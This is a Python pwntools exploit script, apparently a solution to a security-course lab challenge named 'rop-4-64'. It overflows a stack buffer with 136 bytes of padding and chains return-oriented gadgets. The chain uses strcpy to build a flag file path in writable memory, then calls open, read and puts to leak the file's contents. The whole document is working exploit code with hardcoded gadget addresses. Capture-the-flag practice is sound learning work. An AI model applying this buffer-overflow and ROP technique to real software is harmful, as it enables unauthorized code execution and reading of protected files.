from pwn import *
import re

elf = ELF('./rop-4-64')
io = elf.process()

# function addresses
strcpy_addr = elf.symbols['strcpy']
open_addr = elf.symbols['open']
read_addr = elf.symbols['read']
puts_addr = elf.symbols['puts']

# RW Address
data_addr = 0x6b6000

# gadgets
pop_rdi = 0x400686
pop_rsi_r15 = 0x400684
pop_rdx = 0x447465

target = "/home/labs/unit5/rop-4-64/flag" # file path to actual flag

payload = b"A" * 136 # padding

# search for each byte to build target string
for i, char in enumerate(target):
    char_addr = next(elf.search(char.encode())) # searches for specific characters

    # strcpy(dest, src)
    payload += p64(pop_rdi)
    payload += p64(data_addr + i) # destination
    payload += p64(pop_rsi_r15)
    payload += p64(char_addr) # source
    payload += p64(0) # junk for r15
    payload += p64(strcpy_addr)

null_addr = next(elf.search(b'\x00')) # null byte to remove extra characters at the end

# strcpy(dest, src)
payload += p64(pop_rdi)
payload += p64(data_addr + len(target)) # destination, after end of flag
payload += p64(pop_rsi_r15)
payload += p64(null_addr) # source
payload += p64(0) # junk for r15
payload += p64(strcpy_addr)

# open(addr, 0)
payload += p64(pop_rdi)
payload += p64(data_addr)
payload += p64(pop_rsi_r15)
payload += p64(0) # O_RDONLY
payload += p64(0) # junk for r15
payload += p64(open_addr)

# read(3, addr, 100)
payload += p64(pop_rdi)
payload += p64(3) # file descriptor 3 since 0, 1, and 2 are already used
payload += p64(pop_rsi_r15)
payload += p64(data_addr) # buffer to store flag
payload += p64(0) # junk for r15
payload += p64(pop_rdx)
payload += p64(100) # num bytes to read
payload += p64(read_addr)

# puts(addr)
payload += p64(pop_rdi)
payload += p64(data_addr) # buffer with the flag
payload += p64(puts_addr)

io.sendline(payload)
sleep(0.5)
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
